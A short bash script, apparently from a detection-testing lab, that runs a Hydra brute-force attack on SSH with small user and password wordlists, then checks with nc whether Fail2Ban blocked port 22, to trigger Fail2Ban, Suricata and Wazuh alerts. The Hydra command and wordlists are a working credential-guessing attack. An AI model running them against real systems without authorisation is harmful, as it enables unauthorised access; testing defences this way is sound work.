#!/bin/bash
# Brute force SSH bằng Hydra -> sshd auth failures, Fail2Ban ban IP attacker,
# Suricata "SSH connection burst", Wazuh phát hiện brute force.
source "$(dirname "$0")/common.sh"
banner "Hydra brute force SSH (user root, victim) -> $TARGET"
cat > /tmp/users.txt <<U
root
admin
victim
U
cat > /tmp/pass.txt <<P
123456
password
admin
qwerty
letmein
toor
P@ssw0rd
welcome1
P
timeout 120 hydra -L /tmp/users.txt -P /tmp/pass.txt -t 4 -I -f "ssh://$TARGET" || true
banner "Thử lại SSH sau khi Fail2Ban ban (mong đợi timeout/refused)"
timeout 8 bash -c "echo | nc -w 5 $TARGET 22" && echo "Vẫn kết nối được cổng 22" || echo "Cổng 22 đã bị chặn đối với attacker ✔"
